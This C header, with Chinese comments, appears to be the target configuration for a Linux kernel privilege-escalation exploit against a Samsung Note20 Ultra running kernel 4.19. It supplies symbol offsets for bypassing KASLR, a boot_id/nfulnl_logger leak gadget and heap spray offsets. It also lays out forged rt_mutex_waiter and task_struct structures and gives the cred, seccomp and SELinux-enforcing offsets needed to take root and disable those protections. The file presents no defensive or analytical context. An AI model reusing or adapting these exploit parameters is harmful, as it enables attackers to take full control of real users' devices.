#ifndef TARGET_H
#define TARGET_H

/*
 * Target: Samsung Note20 Ultra / SM-N9860 (c2q, Snapdragon 865)
 *   banner : 4.19.113-964403 (Android 13, Samsung backport)
 *   boot   : N9860ZCSDHYD1
 * Provenance: symbols extracted from note20u/out/n986/vmlinux.elf (kallsyms);
 *   struct offsets from disassembly + /root/ksrc source.
 *
 * 地址空间与 k40(oplus 4.19.157) 相同：KIMAGE_TEXT_BASE / DIRECT_MAP_BASE 一致。
 * 差异点：Samsung backport 改了 task_struct 的 pi_* 区域（+0x14..0x20）。
 */

#define BUILD_VARIANT_LABEL "note20u_n9860_a13"
#ifndef BUILD_FINGERPRINT
/* 真机 getprop ro.build.fingerprint 已复核（2026-12-19） */
#define BUILD_FINGERPRINT "samsung/c2qzcx/c2q:13/TP1A.220624.014/N9860ZCSDHYD1:user/release-keys"
#endif

/* ---------------- address space（Note20U 实测，直映射在 0xffffffc000000000，非标准 39-bit 布局） ---------------- */
/*
 * 2026-12-12 修正（依据：解锁的 c2q 参考机 /proc/iomem + 目标 kernel.config）：
 *   - P0_PAGE_OFFSET（直映射基址）= 0xffffffc000000000（不是 k40 的 0xffffff8000000000）。
 *     证据：目标 vmlinux.elf 的 vmemmap_populate `orr #0xffffffc000000000`；
 *           CONFIG_ARM64_VA_BITS=39，三星把直映射放到内核区之上（非标准布局）。
 *   - P0_KERNEL_PHYS_LOAD（_text 物理地址）= 0xa0260000（不是 0x80080000）。
 *     证据：解锁参考机 /proc/iomem `a0260000-a25dffff : Kernel code`；
 *           目标 Image text_offset=0x80000 且 CONFIG_ARM64_RANDOMIZE_TEXT_OFFSET 未开
 *           → 物理加载固定，只有虚拟 KASLR slide 随机。
 *   - VMEMMAP_START = 0xffffffbf00000000（直映射正下方）。
 *   => P0_KERNEL_PHYS_DELTA = 0xa0260000 - 0x80000000 = 0x20260000。
 *   => 直映射别名 = DIRECT_MAP_BASE + (0x20260000 + (sym - _text))，完全与 slide 无关。
 */
#define KIMAGE_TEXT_BASE 0xffffff8008080000ULL
#define P0_PAGE_OFFSET 0xffffffc000000000ULL
#define P0_PHYS_OFFSET 0x80000000ULL
#define P0_KERNEL_PHYS_LOAD 0xa0260000ULL
#define KERNELSNITCH_IDENTITY_START 0xffffffc000000000ULL
#define KERNELSNITCH_IDENTITY_END 0xffffffc300000000ULL
#define DIRECT_MAP_BASE 0xffffffc000000000ULL
#define DIRECT_MAP_END 0xffffffc300000000ULL
#define VMEMMAP_START 0xffffffbf00000000ULL

#define PSELECT_WAITER_WORD_SHIFT 1

/* ---------------- 4.19 适配开关 (同 k40) ---------------- */
#define CFGOPS_4_19_STYLE 1
#define KMALLOC_419 1
#define KMALLOC_PIPE_INDEX 10
#define KMALLOC_PIPE_OBJ_SIZE 0x400
#define KMALLOC_CACHE_TYPES 3
#define ASHMEM_NAME_PREFIX_LEN 0
#define ASHMEM_PREFIX_COUNT 0
#define MM_STRUCT_SZ 0x400

/* ---------------- 符号偏移 (off = sym - KIMAGE_TEXT_BASE)，来自 Note20U vmlinux.elf ---------------- */
#define ASHMEM_MISC_FOPS_OFF 0x02ce5128ULL              /* ashmem_misc(0x...5118) + 0x10 = miscdevice.fops */
#define ASHMEM_FOPS_OFF 0x01aec300ULL
#define ASHMEM_IOCTL_OFF 0x00ed66d4ULL
#define ASHMEM_COMPAT_IOCTL_OFF 0x00ed6f64ULL
#define ASHMEM_MMAP_OFF 0x00ed6fbcULL
#define ASHMEM_OPEN_OFF 0x00ed713cULL
#define ASHMEM_RELEASE_OFF 0x00ed71c4ULL
#define ASHMEM_SHOW_FDINFO_OFF 0x00ed72c4ULL
#define CONFIGFS_READ_ITER_OFF 0x00316054ULL               /* configfs_read_file */
#define CONFIGFS_BIN_WRITE_ITER_OFF 0x00316554ULL          /* configfs_write_bin_file */
#define COPY_SPLICE_READ_OFF 0x0029fa64ULL                 /* generic_file_splice_read */
#define NOOP_LLSEEK_OFF 0x0025a43cULL
#define INIT_TASK_OFF 0x02baf9c0ULL
#define INIT_UTS_NS_OFF 0x02baf788ULL
#define EMPTY_ZERO_PAGE_OFF 0x0245c000ULL
#define ROOT_TASK_GROUP_OFF 0x032c8c00ULL
#define SELINUX_ENFORCING_OFF 0x044ca000ULL                 /* selinux_state; enforcing at +0 */
#define SECURITY_HOOK_HEADS_OFF 0x0244a1f0ULL
#define KMALLOC_CACHES_OFF 0x02449cf0ULL
#define ANON_PIPE_BUF_OPS_OFF 0x019a2900ULL
#define SLIDE_NFULNL_LOGGER_OFF 0x02ba5ea8ULL
#define SLIDE_SYSCTL_BOOTID_OFF 0x03464cecULL

/* KASLR leak：直映射别名已可免 slide；bootid rb-gadget 偏移已从 symbols.json 补全。
 * SLIDE_RANDOM_BOOT_ID_DATA = random_table.boot_id.data 指针槽（写 &nfulnl_logger 进去）。 */
#define SLIDE_LOGGERS_0_1_OFF 0x02ba5dd0ULL        /* [A] loggers[0][0] == nfulnl_logger - 0xd8，内容=&nfulnl_logger */
#define SLIDE_RANDOM_BOOT_ID_DATA_OFF 0x02c4d518ULL /* [A] random_table.boot_id.data 指针槽（symbols.json） */

/* common.h 需要 _IMAGE 变体（KASLR 镜像地址），再经 P0_DATA_ALIAS_CONST 转物理别名 */
#define SLIDE_NFULNL_LOGGER_IMAGE (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_OFF)
#define SLIDE_LOGGERS_0_1_IMAGE (KIMAGE_TEXT_BASE + SLIDE_LOGGERS_0_1_OFF)
#define SLIDE_RANDOM_BOOT_ID_DATA_IMAGE (KIMAGE_TEXT_BASE + SLIDE_RANDOM_BOOT_ID_DATA_OFF)
#define SLIDE_INIT_TASK_IMAGE (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define SLIDE_ROOT_TASK_GROUP_IMAGE (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)
#define SLIDE_SYSCTL_BOOTID_IMAGE (KIMAGE_TEXT_BASE + SLIDE_SYSCTL_BOOTID_OFF)

/* ---------------- 符号宏 ---------------- */
#define ASHMEM_MISC_FOPS (KIMAGE_TEXT_BASE + ASHMEM_MISC_FOPS_OFF)
#define ASHMEM_FOPS (KIMAGE_TEXT_BASE + ASHMEM_FOPS_OFF)
#define ASHMEM_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_IOCTL_OFF)
#define ASHMEM_COMPAT_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_COMPAT_IOCTL_OFF)
#define ASHMEM_MMAP (KIMAGE_TEXT_BASE + ASHMEM_MMAP_OFF)
#define ASHMEM_OPEN (KIMAGE_TEXT_BASE + ASHMEM_OPEN_OFF)
#define ASHMEM_RELEASE (KIMAGE_TEXT_BASE + ASHMEM_RELEASE_OFF)
#define ASHMEM_SHOW_FDINFO (KIMAGE_TEXT_BASE + ASHMEM_SHOW_FDINFO_OFF)
#define CONFIGFS_READ_ITER (KIMAGE_TEXT_BASE + CONFIGFS_READ_ITER_OFF)
#define CONFIGFS_BIN_WRITE_ITER (KIMAGE_TEXT_BASE + CONFIGFS_BIN_WRITE_ITER_OFF)
#define COPY_SPLICE_READ (KIMAGE_TEXT_BASE + COPY_SPLICE_READ_OFF)
#define NOOP_LLSEEK (KIMAGE_TEXT_BASE + NOOP_LLSEEK_OFF)
#define INIT_TASK (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define INIT_UTS_NS (KIMAGE_TEXT_BASE + INIT_UTS_NS_OFF)
#define EMPTY_ZERO_PAGE (KIMAGE_TEXT_BASE + EMPTY_ZERO_PAGE_OFF)
#define ROOT_TASK_GROUP (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)
#define SELINUX_ENFORCING (KIMAGE_TEXT_BASE + SELINUX_ENFORCING_OFF)
#define SECURITY_HOOK_HEADS (KIMAGE_TEXT_BASE + SECURITY_HOOK_HEADS_OFF)
#define KMALLOC_CACHES (KIMAGE_TEXT_BASE + KMALLOC_CACHES_OFF)
#define ANON_PIPE_BUF_OPS (KIMAGE_TEXT_BASE + ANON_PIPE_BUF_OPS_OFF)

/* ---------------- spray 布局 (同 k40，目标无关) ---------------- */
#define LOCK_OFF 0x1350
#define W0_OFF 0x2220
#define FOPS_OFF 0x1000
#define SCRATCH_OFF 0x3000
#define RIGHT_OFF 0x4440
#define LEFT_OFF 0x5550
#define FAKE_TASK_OFF 0x3200

/* ---------------- rt_mutex_waiter (4.19) [C] ---------------- */
#define WAITER_TREE_ENTRY_OFF 0x00
#define WAITER_PI_TREE_ENTRY_OFF 0x18
#define WAITER_TASK_OFF 0x30
#define WAITER_LOCK_OFF 0x38
#define WAITER_PRIO_OFF 0x40
#define WAITER_DEADLINE_OFF 0x48

#define FAKE_WAITER_TREE_PRIO_OFF 0x18
#define FAKE_WAITER_TREE_DEADLINE_OFF 0x20
#define FAKE_WAITER_PI_TREE_ENTRY_OFF 0x28
#define FAKE_WAITER_PI_TREE_PRIO_OFF 0x40
#define FAKE_WAITER_PI_TREE_DEADLINE_OFF 0x48
#define FAKE_WAITER_TASK_OFF 0x50
#define FAKE_WAITER_LOCK_OFF 0x58
#define FAKE_WAITER_WAKE_STATE_OFF 0x60
#define FAKE_WAITER_WW_CTX_OFF 0x68

/* ---------------- task_struct [Note20U] ---------------- */
/* 反汇编确认：pi_lock=0x8c8, pi_waiters=0x8e0, pi_blocked_on=0x8f8 (k40 为 0x8b4/0x8c0/0x8d8) */
#define FAKE_TASK_USAGE_OFF 0x68
#define FAKE_TASK_PRIO_OFF 0xac
#define FAKE_TASK_NORMAL_PRIO_OFF 0xb4
#define FAKE_TASK_TASK_GROUP_OFF 0x3c8
#define FAKE_TASK_PI_LOCK_OFF 0x8a8            /* fake 布局 = 真实 - 0x20 */
#define FAKE_TASK_PI_WAITERS_OFF 0x8c0         /* fake 布局 = 真实 - 0x20 */
#define FAKE_TASK_PI_TOP_TASK_OFF 0x8d0
#define FAKE_TASK_PI_BLOCKED_ON_OFF 0x8d8

#define TASK_PI_LOCK_OFF 0x8c8
#define TASK_PI_WAITERS_OFF 0x8e0
#define TASK_PI_TOP_TASK_OFF 0x8f0
#define TASK_PI_BLOCKED_ON_OFF 0x8f8

/* 以下大部分沿用 k40 4.19 基线；cred/comm 已按 Note20U 反汇编修正（比 k40 +0x10） */
#define MM_OWNER_OFF 0x310
#define TASK_PID_OFF 0x638
#define TASK_TGID_OFF 0x63c
#define TASK_REAL_PARENT_OFF 0x648
#define TASK_ATOMIC_FLAGS_OFF 0x600
#define TASK_REAL_CRED_OFF 0x7f0
#define TASK_CRED_OFF 0x7f8
#define TASK_COMM_OFF 0x800
#define TASK_TASKS_OFF 0x538
#define TASK_THREAD_GROUP_OFF 0x6e8
#define TASK_THREAD_INFO_FLAGS_OFF 0x00
#define TASK_SECCOMP_OFF 0x890            /* [T] 仍需验证，可能受 pi_* 偏移影响 */

/* ---------------- configfs_buffer (4.19) [C] ---------------- */
#define CFG_PAGE_OFF 16
#define CFG_NEEDS_READ_FILL_OFF 64
#define CFG_BIN_BUFFER_OFF 72
#define CFG_BIN_BUFFER_SIZE_OFF 80
#define CFG_CB_MAX_SIZE_OFF 84

/* ---------------- cred / seccomp / selinux [C] ---------------- */
#define CRED_UID_OFF 4
#define CRED_SECUREBITS_OFF 36
#define CRED_CAPS_OFF 40
#define CRED_SECURITY_OFF 120
#define SELINUX_CRED_BLOB_OFF 0
#define SELINUX_CRED_OSID_OFF 0
#define SELINUX_CRED_SID_OFF 4
#define SECCOMP_MODE_OFF 0x00
#define SECCOMP_FILTER_OFF 0x08
#define TIF_SECCOMP_BIT 11
#define PFA_NO_NEW_PRIVS_BIT 0

/* ---------------- struct page [C] ---------------- */
#define STRUCT_PAGE_SIZE 0x40
#define STRUCT_PAGE_COMPOUND_HEAD_OFF 0x08
#define STRUCT_SLAB_CACHE_OFF 0x18
#define STRUCT_PAGE_TYPE_OFF 0x30

/* ---------------- pipe (LEGACY 4.19 layout) [C] ---------------- */
#define PIPE_BUFFER_SIZE 0x28
#define PIPE_BUFFER_SLOTS 16
#define PIPE_BUF_FLAG_CAN_MERGE 0x10
#define PIPE_INODE_INFO_STRUCT_SIZE 0x88
#define PIPE_NRBUFS_OFF 0x38
#define PIPE_CURBUF_OFF 0x3c
#define PIPE_BUFFERS_OFF 0x40
#define PIPE_READERS_OFF 0x44
#define PIPE_WRITERS_OFF 0x48
#define PIPE_FILES_OFF 0x4c
#define PIPE_TMP_PAGE_OFF 0x60
#define PIPE_BUFS_OFF 0x78
#define PIPE_USER_OFF 0x80

/* ---------------- file_operations (4.19) [C] ---------------- */
#define FOPS_OWNER_OFF 0x00
#define FOPS_LLSEEK_OFF 0x08
#define FOPS_READ_OFF 0x10
#define FOPS_WRITE_OFF 0x18
#define FOPS_READ_ITER_OFF 0x20
#define FOPS_WRITE_ITER_OFF 0x28
#define FOPS_IOCTL_OFF 0x48
#define FOPS_COMPAT_IOCTL_OFF 0x50
#define FOPS_MMAP_OFF 0x58
#define FOPS_OPEN_OFF 0x68
#define FOPS_RELEASE_OFF 0x78
#define FOPS_SPLICE_READ_OFF 0xc0
#define FOPS_SHOW_FDINFO_OFF 0xd8

#endif
